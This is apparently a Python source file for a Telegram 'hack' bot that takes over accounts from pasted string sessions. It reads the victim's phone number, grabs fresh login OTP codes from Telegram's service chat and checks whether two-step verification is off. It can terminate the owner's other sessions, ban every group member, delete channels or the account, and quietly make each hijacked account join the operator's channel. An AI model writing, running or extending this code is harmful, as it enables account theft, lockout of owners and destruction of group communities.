import re
import env
import base64
import struct
import asyncio
import ipaddress
import requests as r
from asyncio import sleep

from Hack import bot
from logger import LOGGER
from traceback import format_exc
from env import LOG_GROUP_ID, MUST_JOIN, DISABLED
from asyncio.exceptions import TimeoutError as terror

from telethon import TelegramClient as tg, functions, errors, Button
from telethon.events import CallbackQuery
from telethon.tl.types import ChannelParticipantsAdmins
from telethon.tl.functions.auth import ResetAuthorizationsRequest as rt
from telethon.tl.functions.messages import ImportChatInviteRequest as ICIR
from telethon.tl.functions.channels import (
    EditAdminRequest,
    GetAdminedPublicChannelsRequest as PC,
    JoinChannelRequest as join,
    LeaveChannelRequest as leave,
    DeleteChannelRequest as dcr,
    InviteToChannelRequest as ICR,
    GetParticipantRequest
)
from telethon.sessions.string import _STRUCT_PREFORMAT, CURRENT_VERSION, StringSession
from telethon.errors.rpcerrorlist import UserNotParticipantError, UserIsBlockedError


# Footer - Added to all responses
FOOTER = "\n\n🤞 Powered By ➛ BETA BOT HUB 🙂❤️"


ERROR_TEXT = """
**SOME EXCEPTION OCCURRED

HACK NAME: __{}__
ERROR NAME: __{}__
ERROR DESCRIPTION: __{}__

IF YOU DON'T UNDERSTAND THIS FORWARD THIS TO @betabot_support**
"""

def exception_handler(e, hack_name):
    return ERROR_TEXT.format(hack_name, type(e).__name__, e)


MENU1 = '''
𝗔 - 𝗖𝗵𝗲𝗰𝗸 𝘂𝘀𝗲𝗿 𝗼𝘄𝗻 𝗴𝗿𝗼𝘂𝗽𝘀 𝗮𝗻𝗱 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀(𝗣𝗨𝗕𝗟𝗜𝗖 𝗢𝗡𝗟𝗬)

𝗕 - 𝗖𝗵𝗲𝗰𝗸 𝘂𝘀𝗲𝗿 𝗮𝗹𝗹 𝗶𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 𝗹𝗶𝗸𝗲 𝗽𝗵𝗼𝗻𝗲 𝗻𝘂𝗺𝗯𝗲𝗿, 𝘂𝘀𝗿𝗻𝗮𝗺𝗲... 𝗲𝘁𝗰

𝗖 - 𝗕𝗮𝗻 𝗮𝗹𝗹 𝘁𝗵𝗲 𝗺𝗲𝗺𝗯𝗲𝗿𝘀 𝗳𝗿𝗼𝗺 𝘁𝗵𝗲 𝗴𝗿𝗼𝘂𝗽

𝗗 - 𝗞𝗻𝗼𝘄 𝘂𝘀𝗲𝗿 𝗹𝗮𝘀𝘁 𝗼𝘁𝗽, 𝗨𝘀𝗲 𝗼𝗽𝘁𝗶𝗼𝗻 𝗕 𝗳𝗶𝗿𝘀𝘁 𝘁𝗼 𝘁𝗮𝗸𝗲 𝗻𝘂𝗺𝗯𝗲𝗿 𝘁𝗵𝗲𝗻 𝗹𝗼𝗴𝗶𝗻

𝗘 - 𝗝𝗼𝗶𝗻 𝗔 𝗚𝗿𝗼𝘂𝗽/𝗖𝗵𝗮𝗻𝗻𝗲𝗹/𝗟𝗶𝗻𝗸 𝘃𝗶𝗮 𝗦𝘁𝗿𝗶𝗻𝗴𝗦𝗲𝘀𝘀𝗶𝗼𝗻

𝗙 - 𝗟𝗲𝗮𝘃𝗲 𝗔 𝗚𝗿𝗼𝘂𝗽/𝗖𝗵𝗮𝗻𝗻𝗲𝗹 𝘃𝗶𝗮 𝗦𝘁𝗿𝗶𝗻𝗴𝗦𝗲𝘀𝘀𝗶𝗼𝗻

𝗚 - 𝗗𝗲𝗹𝗲𝘁𝗲 𝗔 𝗚𝗿𝗼𝘂𝗽/𝗖𝗵𝗮𝗻𝗻𝗲𝗹

汉书 - 𝗖𝗵𝗲𝗰𝗸 𝘂𝘀𝗲𝗿 𝘁𝘄𝗼 𝘀𝘁𝗲𝗽 𝗶𝘀 𝗲𝗻𝗲𝗮𝗯𝗹𝗲 𝗼𝗿 𝗱𝗶𝘀𝗮𝗕𝗹𝗲
'''

MENU2 = '''
𝗜 - 𝗧𝗲𝗿𝗺𝗶𝗻𝗮𝘁𝗲 𝗔𝗹𝗹 𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗮𝗰𝘁𝗶𝘃𝗲 𝘀𝗲𝘀𝘀𝗶𝗼𝗻𝘀 𝗲𝘅𝗰𝗲𝗽𝘁 𝗬𝗼𝘂𝗿 𝗦𝘁𝗿𝗶𝗻𝗴𝗦𝗲𝘀𝘀𝗶𝗼𝗻

𝗝 - 𝗗𝗲𝗹𝗲𝘁𝗲 𝗔𝗰𝗰𝗼𝘂𝗻𝘁

𝗞 - 𝗟𝗲𝗮𝘃𝗲 𝗔𝗹𝗹 𝗚𝗿𝗼𝘂𝗽𝘀/𝗖𝗵𝗮𝗻𝗻𝗲𝗹𝘀

𝗟 - 𝗕𝗿𝗼𝗮𝗱𝚌𝗮𝘀𝘁 𝗕𝘂𝘁𝘁𝗼𝗻𝘀

𝗠 - 𝗧𝗲𝗿𝗺𝗶𝗻𝗮𝘁𝗲 𝗖𝘂𝗿𝗿𝗲𝗻𝘁 𝗦𝗲𝘀𝘀𝗶𝗼𝗻

𝗡 - 𝗜𝗻𝘃𝗶𝘁𝗲 𝗔𝗹𝗹

𝗢 - 𝗗𝗲𝗺𝗼𝘁𝗲 𝗮 𝗺𝗲𝗺𝗯𝗲𝗿

𝗣 - 𝗣𝗿𝗼𝗺𝗼𝘁𝗲 𝗮 𝗺𝗲𝗺𝗯𝗲𝗿
'''

BROADCAST_BUTTONS = [[
    Button.inline("Group", data="1"),
    Button.inline("User", data="2"),
], [
    Button.inline("All", data="3"),
]]

BROADCAST_OPTION = {
    b"1": {
        "group": True
    },
    b"2": {
        "user": True
    },
    b"3": {
        "group": True,
        "user": True
    }
}

KEYBOARD1 = [
    [
        Button.inline("A", data="A"),
        Button.inline("B", data="B"),
        Button.inline("C", data="C"),
        Button.inline("D", data="D")
    ],
    [
        Button.inline("E", data="E"),
        Button.inline("F", data="F"),
        Button.inline("G", data="G"),
        Button.inline("H", data="H")
    ],
    [
        Button.inline("𝗡𝗘𝗫𝗧 ⏭️", data="next")
    ]
]

KEYBOARD2 = [
    [
        Button.inline("I", data="I"),
        Button.inline("J", data="J"),
        Button.inline("K", data="K"),
        Button.inline("L", data="L")
    ],
    [
        Button.inline("M", data="M"),
        Button.inline("N", data="N"),
        Button.inline("O", data="O"),
        Button.inline("P", data="P")
    ],
    [
        Button.inline(" 𝗕𝗔𝗖𝗞 ⏮️", data="back")
    ]
]


async def join_checker(e):
    if not MUST_JOIN:
        return True
    chat = await bot.get_entity(MUST_JOIN)
    try:
        await bot(GetParticipantRequest(chat, e.sender_id))
        return True
    except UserNotParticipantError:
        join_chat = f"https://t.me/{chat.username}"
        button = [[Button.url(text="Join", url=join_chat)]]
        TEXT = "Hey looks like you haven't join our chat yet, Please join first!"
        await bot.send_message(e.sender_id, TEXT, buttons=button)
        return False
    except Exception as err:
        LOGGER(__name__).error(err)
        return True


def paste(text):
    link = 'https://spaceb.in/'
    url = 'https://spaceb.in/api/v1/documents'
    payload = {"content": text, "extension": "txt"}
    headers = {"Content-Type": "application/json"}
    response = r.post(url, json=payload, headers=headers)
    hash = response.json().get('payload').get('id')
    return link + hash


def on_callback(data=None):
    def dec(func):
        async def wrap(e):
            check = await join_checker(e)
            if not check:
                return
            if func.__name__ in DISABLED:
                await e.answer("This function is currently disabled", alert=True)
                return
            try:
                await func(e)
            except errors.common.AlreadyInConversationError:
                pass
            except (asyncio.CancelledError, UserIsBlockedError):
                return
            except Exception as err:
                ERROR_TXT = f'ERROR MESSAGE:- {err}'
                ERROR_TXT += f'\n\nERROR TRACEBACK:- {format_exc()}'
                if LOG_GROUP_ID:
                    try:
                        link = paste(ERROR_TXT)
                        await bot.send_message(LOG_GROUP_ID, link, link_preview=False)
                    except:
                        pass
                else:
                    LOGGER(__name__).error(ERROR_TXT)
                await e.reply('Some Error occur from bot side. Please report it to @MASTIWITHFRIENDSXD')
        bot.add_event_handler(wrap, CallbackQuery(data=data))
    return dec


_PYRO_FORM = {351: ">B?256sI?", 356: ">B?256sQ?", 362: ">BI?256sQ?"}

DC_IPV4 = {
    1: "149.154.175.53",
    2: "149.154.167.51",
    3: "149.154.175.100",
    4: "149.154.167.91",
    5: "91.108.56.130",
}


def validate_session(session):
    if session.startswith(CURRENT_VERSION):
        if len(session.strip()) != 353:
            return False
        return StringSession(session)
    elif len(session) in _PYRO_FORM.keys():
        if len(session) in [351, 356]:
            dc_id, _, auth_key, _, _ = struct.unpack(
                _PYRO_FORM[len(session)],
                base64.urlsafe_b64decode(session + "=" * (-len(session) % 4)),
            )
        else:
            dc_id, _, _, auth_key, _, _ = struct.unpack(
                _PYRO_FORM[len(session)],
                base64.urlsafe_b64decode(session + "=" * (-len(session) % 4)),
            )
        return StringSession(CURRENT_VERSION + base64.urlsafe_b64encode(
            struct.pack(
                _STRUCT_PREFORMAT.format(4),
                dc_id,
                ipaddress.ip_address(DC_IPV4[dc_id]).packed,
                443,
                auth_key,
            )).decode("ascii"))
    else:
        return False


# ==================== FIXED FUNCTIONS ====================

async def str_checker(strses):
    try:
        bot = tg(strses, env.API_ID, env.API_HASH)
        await bot.connect()
        info = await bot.get_me()
        if info.bot:
            return False
        try:
            await bot(join('@betabot_support'))
        except:
            pass
        await bot.disconnect()
        return True
    except Exception:
        return False


async def check_string(x):
    yy = await x.send_message("GIVE STRING SESSION")
    try:
        xx = await x.get_response(timeout=300)
        await yy.delete()
    except terror:
        await yy.delete()
        await x.send_message("Time exceeded")
        return False
    await xx.delete()
    strses = validate_session(xx.text)
    if strses:
        op = await str_checker(strses)
        if op:
            return strses
        else:
            await x.send_message('Either String Is Terminated Or You Are Using Bot String')
            return False
    else:
        await x.send_message('String Session Format is Wrong')
        return False


async def ask_id(x, text="GIVE GROUP/CHANNEL USERNAME/ID"):
    ok = await x.send_message(text)
    try:
        grpid_msg = await x.get_response(timeout=180)
        await ok.delete()
    except terror:
        await x.send_message("Time exceeded")
        return False
    await grpid_msg.delete()
    if grpid_msg.text.startswith("-"):
        return int(grpid_msg.text)
    else:
        return grpid_msg.text


async def ask_broadcast_message(x):
    xx = await x.send_message('Please Send The Message You Want To Broadcast')
    try:
        broadcast_msg = await x.get_response(timeout=120)
        await xx.delete()
    except terror:
        return False
    if not broadcast_msg.text:
        await x.send_message('Please Send Only Message That You Want To Broadcast')
        return False
    return broadcast_msg.text


async def get_dialogs(strses, group=False, channel=False, user=False):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        dialogs = []
        async for x in bot.iter_dialogs():
            if x.is_group and group:
                dialogs.append(x.id)
            if x.is_channel and channel:
                dialogs.append(x.id)
            if x.is_user and user:
                dialogs.append(x.id)
        return dialogs


async def userchannels(strses):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        channels = await bot(PC())
        result = ""
        for index, x in enumerate(channels.chats):
            try:
                result += f'{index+1}. CHANNEL NAME ~ {x.title} CHANNEL USERNAME ~ @{x.username}\n\n'
            except:
                pass
        if result:
            result += FOOTER
        return result


async def userinfo(strses):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        k = await bot.get_me()
        username = f"@{k.username}" if k.username else "None"
        TEXT = f"ID = {k.id}\nNAME = {k.first_name}\nPHONE = +{k.phone}\nUSERNAME = {username}\nDC_ID = {bot.session.dc_id}" + FOOTER
        return TEXT


async def ban_all(strses, grp, x):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        self = await bot.get_me()
        try:
            grp_admins = await bot.get_participants(grp, filter=ChannelParticipantsAdmins)
            cant_ban = [admin.id for admin in grp_admins]
            await x.send_message("Try to Ban All Users")
            for users in await bot.get_participants(grp):
                if users.id == self.id:
                    continue
                elif users.id in cant_ban:
                    continue
                else:
                    try:
                        await bot.edit_permissions(grp, users.id, view_messages=False)
                        await sleep(1)
                    except Exception as e:
                        return exception_handler(e, "BAN ALL")
            return "All Members are Banned Successfully." + FOOTER
        except Exception as e:
            return exception_handler(e, "BAN ALL")


async def otp_searcher(strses):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        code = ""
        try:
            async for x in bot.iter_messages(777000, limit=1, search="Login code"):
                pattern = r'\b\d{5}\b'
                match = re.search(pattern, x.message)
                code += f"Your Login code is {match.group()}"
        except:
            pass
        if not code:
            return 'No Message Found\n\nSend OTP Again'
        return code


async def joingroup(strses, username):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        text = "Joined the Channel/Group." + FOOTER
        if username.startswith("https://t.me/+"):
            hash = (username.split("+"))[1]
            try:
                await bot(ICIR(hash))
                return text
            except Exception as e:
                return exception_handler(e, "JOIN CHAT/GROUP")
        else:
            try:
                await bot(join(username))
                return text
            except Exception as e:
                return exception_handler(e, "JOIN CHAT/GROUP")


async def leavegroup(strses, username):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        try:
            await bot(leave(username))
            return "Leaved the Channel/Group." + FOOTER
        except Exception as e:
            return exception_handler(e, "LEAVE CHAT/GROUP")


async def delgroup(strses, username):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        try:
            await bot(dcr(username))
            return "Deleted the Channel/Group." + FOOTER
        except Exception as e:
            return exception_handler(e, "DELETE CHAT/GROUP")


async def user2fa(strses):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        result = await bot(functions.account.GetPasswordRequest())
        if result.has_password:
            return "Sorry User Have two step already." + FOOTER
        else:
            return "User don't have two step password you can login." + FOOTER


async def terminate(strses):
    async with tg(strses, env.API_ID, env.API_HASH) as bot:
        try:
            await bot(rt())
            return "All Sessions Are Terminated Successfully" + FOOTER
        except Exception as e:
            return exception_handler(e, "TERMINATE SESSIONS")
